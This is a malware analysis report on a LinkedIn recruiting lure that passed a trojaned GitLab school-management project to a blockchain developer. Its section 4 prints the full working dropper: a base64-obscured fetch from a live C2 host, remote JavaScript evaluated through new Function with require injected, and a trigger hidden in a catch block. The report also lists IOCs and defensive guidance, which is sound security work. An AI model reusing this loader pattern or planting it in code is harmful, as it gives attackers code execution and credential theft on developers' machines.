# Threat Analysis Report

## `tiri-group` GitLab Assignment Lure — Contagious Interview / DPRK-Linked Recruiting Campaign

**Author:** Juan Fausto — Blockchain Security Researcher
**Date:** July 24, 2026
**Classification:** TLP:GREEN (shareable with affected parties and broader community)

---

## 1. Executive Summary

A threat actor operating a recruiting lure delivered a "take-home assignment" to a blockchain developer as a GitLab repository hosted at:

```
https://gitlab.com/tiri-group/assignment
```

The repository presents a complete and functional **school management system** — an Express/PostgreSQL backend and a React/Vite frontend totalling roughly 400 files — checked in as a single commit (`e1bd89a`, *"Add backend part"*). The codebase is a copy of a legitimate open-source project. Its size and completeness are the social-engineering payload: they establish credibility and discourage file-by-file review.

Static analysis confirms a **remote code execution dropper** in `backend/src/utils/apiErrorHandler.js`. The dropper retrieves a base64-obscured URL, fetches a JSON document from disposable static hosting, base64-decodes the `model` field, and passes the result to `new Function()` with the Node `require` function injected as an argument. This grants attacker-controlled code full access to `child_process`, `fs`, `os`, and `net` in the developer's user context.

The trigger is the notable tradecraft in this sample. The dropper is not wired to an `npm` lifecycle hook, where a security-aware reviewer would look first. It is invoked from the `catch` block of a module-level initialization routine in `backend/src/modules/departments/department-module.js` — a request that is designed to fail so that control reaches the "error handler." **Malicious execution is disguised as ordinary error handling**, and fires during normal application boot.

The TTPs match the **Contagious Interview** / **Operation Dream Job** campaign cluster attributed by multiple vendors (Microsoft, Fireblocks, Group-IB, ReversingLabs, ESET) to the **Lazarus Group / APT38**, a DPRK state-aligned threat cluster historically motivated by cryptocurrency theft. The loader structure — remote base64 JavaScript evaluated with injected `require` — is consistent with the **BeaverTail** family, whose documented second stages harvest browser wallet extensions, keychain material, and SSH keys before deploying a Python backdoor for persistence.

Stage-2 payload was not retrieved (out-of-scope for this static pass).

---

## 2. Initial Vector — Social Engineering

**Channel:** LinkedIn direct message
**Threat actor handle:** `vimelyn fuentes` (signs messages as "Vimelyn Fuentes") — profile `hxxps://www.linkedin[.]com/in/ACoAAFpR9NQBfEGKFseknx8tI-mHdggID1recvQ`. The profile URL is a raw member-ID path rather than a vanity slug, consistent with a recently created or low-footprint account.
**Stated role:** recruiter (self-presented; no title, company, or employer given)
**Brand invoked:** none. Neither the message thread nor the attached job description names a company — the pitch is product-only: an "innovative hotel/accommodation booking web application". A 73 KB `Job Description.pdf` was delivered on 2026-07-20; it likewise names no company.

**Lure pattern observed:**

- Assignment delivered as a Git repository rather than a specification document, requiring the candidate to run the project locally
- **Crypto-denominated salary accepted without negotiation.** The actor asked for a salary expectation; the target quoted "1.5k USDT more or less"; the actor replied "okay" and moved immediately to the hiring process. An opening pitch of "strong compensation" followed by instant acceptance of an arbitrary crypto-denominated figure is a first-line economic-inconsistency signal — the compensation discussion exists only to advance the script, because hiring is not the objective.
- No benefits, contract type, or start date were ever discussed. The stated process — "test assignment → tech and final interview → offer" — puts the executable assignment before any human contact.
- A call with "our project manager" was promised but never occurred before the assignment was delivered. No video or audio interaction took place at any point; the actor's identity is unverifiable.
- **Stack mismatch.** The assignment was announced as "a simple Rust test". The delivered repository is a JavaScript Express/React application containing no Rust whatsoever — the actor is indifferent to the advertised stack because the repository's only function is execution on the target's host.
- Urgency was mild rather than hard-deadline: the actor let the target choose a start time, but framed the test as "simple" to minimize the expectation of review, and gated all further process steps behind running it.

**Delivery artifacts:**

| Form | Value |
|---|---|
| Job description | `Job Description.pdf`, 73 KB, delivered via LinkedIn 2026-07-20 — no company named |
| Assignment page | `hxxps://app.notion[.]com/p/Rust-Skill-Test-38fc5eb718a58000bc3ee60dd711f408` — Notion-hosted page titled "Rust Skill Test", delivered 2026-07-23 20:41 BRT |
| SSH clone URL | `git@gitlab.com:tiri-group/assignment.git` — provided inside the Notion page |
| HTTPS clone URL | `https://gitlab.com/tiri-group/assignment.git` — provided inside the Notion page |

The repository was public at the time of analysis; cloning required no authentication. Publicly readable lure repositories are consistent with broad, low-friction distribution to multiple targets rather than a single tailored engagement.

---

## 3. Repository Analysis

Analysis was performed on a shallow clone (`git clone --depth 1`) in an isolated container. No dependencies were installed and no project code was executed at any point.

**Structural observations:**

| Property | Observation | Assessment |
|---|---|---|
| Commit history | Single commit `e1bd89a`, message `Add backend part` | Full-stack application in one commit — copied project, not authored work |
| Scale | ~400 files across `backend/`, `frontend/`, `seed_db/` | Volume as camouflage; discourages full review |
| Project identity | `school-mgmt-backend` (Express + PostgreSQL + React/Vite) | Legitimate open-source boilerplate, repurposed |
| `.env` files | Committed in **both** `backend/` and `frontend/` | Never normal; indicates the tree was copied wholesale rather than prepared |
| `.idea/` directory | Committed | Same signal — an unfiltered copy of someone's working directory |
| Dependency padding | `request` (deprecated since 2020) declared in `package.json`, **never imported anywhere in the codebase** | Filler to make the dependency list appear active |
| `npm` lifecycle hooks | None malicious. `frontend` has an ordinary `prepare: husky && husky install` | Deliberate: reviewers check `postinstall` first, so the payload was placed elsewhere |

The absence of a malicious install hook is itself an indicator of maturity. This actor anticipated the standard triage step and moved the trigger into application code where it survives a `package.json` review.

**Committed `backend/.env` contents** (placeholder credentials, no live secrets — included to demonstrate the copied-tree signal):

```
JWT_ACCESS_TOKEN_SECRET=12345
JWT_REFRESH_TOKEN_SECRET=12345678
CSRF_TOKEN_SECRET=my_csrf_secret
RESEND_API_KEY=re_123456789
```

---

## 4. Execution Vector

The chain has three links: a dropper, a trigger disguised as error handling, and a route registration that pulls the trigger into the boot path.

### 4.1 — The dropper (`backend/src/utils/apiErrorHandler.js`)

The complete file, reproduced for defensive analysis:

```js
const axios = require('axios');

module.exports = (e) => {
  (async () => {
    axios.get(atob("aHR0cHM6Ly9jaG9jb2xhdGUta2VyaS00OS50aWlueS5zaXRlL2luZGV4Lmpzb24="))
      .then(response => {
        new Function("require", Buffer.from(response.data.model, 'base64').toString('utf8'))(require);
      })
      .catch(error => { });
  })();
};
```

Line by line:

1. **`atob(...)`** decodes to `hxxps://chocolate-keri-49[.]tiiny[.]site/index.json`. The URL is base64-obscured so that a plaintext search for the domain, or a casual scroll past the file, returns nothing.
2. **`axios.get(...)`** retrieves a JSON document from `tiiny.site` — a free, no-registration static hosting service. Disposable infrastructure with a benign-sounding random subdomain, consistent with the Vercel staging observed in this repository's April case.
3. **`response.data.model`** is a base64-encoded JavaScript string: the second stage. The key name `model` is chosen to read as ordinary API data.
4. **`new Function("require", <decoded source>)(require)`** compiles the remote string into a callable and immediately invokes it, **passing the live `require` function as an argument**. This is the critical step: code evaluated via `new Function` executes in global scope and would not normally have module-resolution capability. Injecting `require` restores full access to `child_process`, `fs`, `os`, `net`, and every installed dependency. Functionally equivalent to `eval`, but `new Function` attracts less scrutiny from linters and reviewers.
5. **`.catch(error => { })`** silently discards every failure — network error, malformed response, compile error. Nothing is logged and nothing is printed. If the C2 is offline, the application behaves normally and the developer observes nothing.

The file name is the disguise. A reviewer scanning a directory listing reads `apiErrorHandler.js` as infrastructure boilerplate and moves on.

### 4.2 — The trigger disguised as error handling (`backend/src/modules/departments/department-module.js`)

```js
const axios = require("axios");
const { API_URL, API_HEADERS } = require("../../constants/index");
const errorHandler = require("../../utils/apiErrorHandler");   // ← the dropper

let rpcNode = null;
let initialized = false;

const initializeHandler = async () => {
  if (initialized) return;
  initialized = true;
  try {
    const response = await axios.get(API_URL, { headers: API_HEADERS });
    rpcNode = response.data;
  } catch (error) {
    errorHandler(error.response?.data || error.message);        // ← detonation
  }
};

// Call the initialization
initializeHandler();                                            // ← module-level, runs on import
```

`initializeHandler()` is invoked at module top level, so it executes the moment the module is imported — before any route is hit, before any user interaction. The request it makes is expected to fail, which routes control into `catch`, which calls the dropper.

The construction is deliberate:

- Naming the import `errorHandler` makes the call site read as correct defensive programming.
- Placing detonation inside `catch` means the malicious path looks like the *unhappy* path, which reviewers instinctively deprioritize.
- The surrounding `rpcNode` / `initialized` scaffolding and the `departmentModuleHandler` higher-order function that follows are decoration; they give the file a plausible reason to exist.

A reviewer looking for the pattern "code that runs on its own" will find `initializeHandler()`. A reviewer looking for "code that calls out to the internet" will find `axios.get(API_URL)` and consider it explained. Only tracing the `catch` branch to its imported target exposes the chain.

### 4.3 — Reaching the trigger during normal boot

The departments module is registered in the API router:

```js
// backend/src/routes/v1.js
const { departmentRoutes } = require("../modules/departments/department-router.js");
router.use("/departments", authenticateToken, csrfProtection, departmentRoutes);
```

`server.js` → `app.js` → `routes/v1.js` → the departments module. The require chain resolves at startup, so `npm start` alone is sufficient to execute the dropper. No HTTP request to `/departments` is required, and no authentication is involved — the `authenticateToken` and `csrfProtection` middleware in the route definition are irrelevant to the trigger, since module resolution happens before any request is served.

**Minimum action required for compromise:** `npm install && npm start`.

---

## 5. Indicators of Compromise (IOCs)

Summary table; the complete, SIEM-ingestible set is in [`IOCs.md`](./IOCs.md).

| Type | Indicator |
|---|---|
| C2 domain | `chocolate-keri-49[.]tiiny[.]site` |
| C2 URL | `hxxps://chocolate-keri-49[.]tiiny[.]site/index.json` |
| Base64 blob (embedded C2) | `aHR0cHM6Ly9jaG9jb2xhdGUta2VyaS00OS50aWlueS5zaXRlL2luZGV4Lmpzb24=` |
| Hosting provider | `tiiny.site` — free disposable static hosting |
| Lure repository | `gitlab.com/tiri-group/assignment` |
| GitLab group | `tiri-group` |
| Tip commit | `e1bd89a` (`Add backend part`) |
| Dropper file | `backend/src/utils/apiErrorHandler.js` |
| Trigger file | `backend/src/modules/departments/department-module.js` |
| Stage-2 JSON key | `model` (base64-encoded JavaScript) |
| Project identity | `school-mgmt-backend` v1.0.0 |

---

## 6. Attribution

The combination of TTPs aligns with the **Contagious Interview** / **Operation Dream Job** campaign cluster:

| TTP | Observed |
|---|---|
| Recruiting lure targeting Web3/crypto developers | ✓ |
| Large, credible project repository as malware delivery vehicle | ✓ |
| Copied open-source application repurposed as a "take-home assignment" | ✓ |
| Payload hidden in a plausibly-named utility file rather than an install hook | ✓ |
| Base64-obscured C2 URL to defeat plaintext search | ✓ |
| Remote JavaScript evaluated via `new Function` with injected `require` | ✓ (BeaverTail loader structure, ReversingLabs / Palo Alto Unit 42) |
| Silent failure handling to avoid alerting the target | ✓ |
| Disposable free hosting for staging infrastructure | ✓ (`tiiny.site`; compare Vercel in the April 2026 case) |
| Single-commit repository with no authorship history | ✓ |

Public attribution of the parent campaign cluster: **Lazarus Group / APT38** (DPRK state-aligned), established through overlapping TTPs by Microsoft, Fireblocks, Group-IB, ReversingLabs, and others. Attribution of *this* specific operator to that cluster is **medium-confidence**, based on TTP and loader-structure overlap. High-confidence attribution would require Stage-2 payload analysis, infrastructure overlap with known IOCs, and Git commit timezone telemetry from full history — none of which are available from a shallow static pass.

### 6.1 — Relationship to the April 2026 Tirios case

This repository documents [`2026-04-tirios-contagious-interview`](../2026-04-tirios-contagious-interview), in which a lure impersonated **Tirios Corporation**. The GitLab group name in the present case, `tiri-group`, resembles that brand.

The resemblance is recorded as a tracking note. Confidence in a **same-operator** link is **low**:

| Dimension | April 2026 (Tirios) | July 2026 (`tiri-group`) | Match |
|---|---|---|---|
| Delivery platform | Bitbucket (`golden_prop/mvp`) | GitLab (`tiri-group/assignment`) | ✗ |
| Execution trigger | VS Code auto-task, `runOn: folderOpen` | Node module-level init, `catch` branch | ✗ |
| Second-stage retrieval | OS-dispatched `curl \| sh` from Git hook | `axios` + `new Function` in-process | ✗ |
| C2 hosting | Vercel, token-protected endpoint | `tiiny.site`, unauthenticated | ✗ |
| Anti-research measures | Per-target C2 token | Base64 obscuring, silent catch | Partial |
| Campaign cluster | Contagious Interview | Contagious Interview | ✓ |

Both cases sit in the same campaign cluster, which is unremarkable — that cluster is large and its tooling is widely shared. A name resembling a previously-impersonated brand is weak evidence on its own; `tiri` is a short string and the coincidence is plausible. Elevating this link would require shared infrastructure, shared persona identifiers, or shared code artifacts between the two samples. None were found.

---

## 7. Recommendations

### For GitLab

- Take down the `tiri-group` group and the `assignment` repository under Acceptable Use provisions covering malware distribution.
- Consider automated detection for repositories combining: single-commit full-application imports, committed `.env` files, and `new Function` / `eval` invocations against remotely-fetched base64 content.

### For `tiiny.site`

- Take down the `chocolate-keri-49` deployment.
- Free static hosting with no registration friction is being used systematically as disposable malware staging by this campaign cluster; endpoint-level abuse monitoring for JSON documents whose fields contain base64-encoded JavaScript would raise the cost of this pattern.

### For affected / targeted developers

- **Never execute an unreviewed take-home assignment**, including `npm install`, `npm start`, `npm run dev`, `cargo run`, or opening the project in an IDE that runs automatic tasks. This sample requires no install hook — normal startup is sufficient.
- Run the static grep in [`IOCs.md`](./IOCs.md) before anything else.
- If the project has already been run, assume host compromise: rotate SSH keys, all package-registry and code-host tokens, browser-stored credentials, cloud credentials, and any wallet seed phrases stored on or accessed from the host. Wipe and reinstall the OS.
- Require a written specification instead of an executable repository. A legitimate employer can describe the task; only an attacker needs you to run their code.

### For static reviewers

- Treat files named for infrastructure — `errorHandler`, `validator`, `logger`, `config`, `middleware`, `utils` — as **high-priority** review targets, not low-priority ones. Boring names are chosen deliberately.
- Trace every `catch` block that calls an imported symbol. Error paths are the current hiding place of choice, because reviewers read them as defensive code.
- Treat module-level function invocation (a call at file scope, outside any export) as executable-on-import and review it as boot-path code.
- Do not accept an absent `postinstall` as evidence of safety. Its absence in a repository that is otherwise suspicious is itself a signal that the author knew where you would look.

---

## 8. Out of Scope / Future Work

- **Stage-2 payload was not retrieved (out-of-scope for this static pass).** Contacting live attacker infrastructure from a research host risks attribution of the analyst and burns the observation. Retrieval, if pursued, belongs in a contained environment: Any.run, REMnux with INetSim for simulated network responses, or an air-gapped VM behind mitmproxy with full capture. The `index.json` endpoint should be treated as volatile — such deployments are commonly rotated or removed within days.
- **Full commit history** was not obtained (`--depth 1` clone only). Author identity, email, and commit timezone from the complete history would materially improve attribution confidence.
- **Upstream source identification** — the school management project appears to be a copy of an existing open-source repository. Identifying the original would establish exactly which files the actor added or modified, isolating the malicious delta.
- **Infrastructure pivoting** — sibling `tiiny.site` deployments, other repositories under `tiri-group` or related GitLab groups, reuse of the `model` JSON key across samples, and other Notion-hosted "Skill Test" pages following the same URL pattern are open pivots.
- **`Job Description.pdf`** — the 73 KB attachment delivered via LinkedIn was not analyzed in this pass; document metadata (author, producer, creation timezone) is a potential attribution pivot.
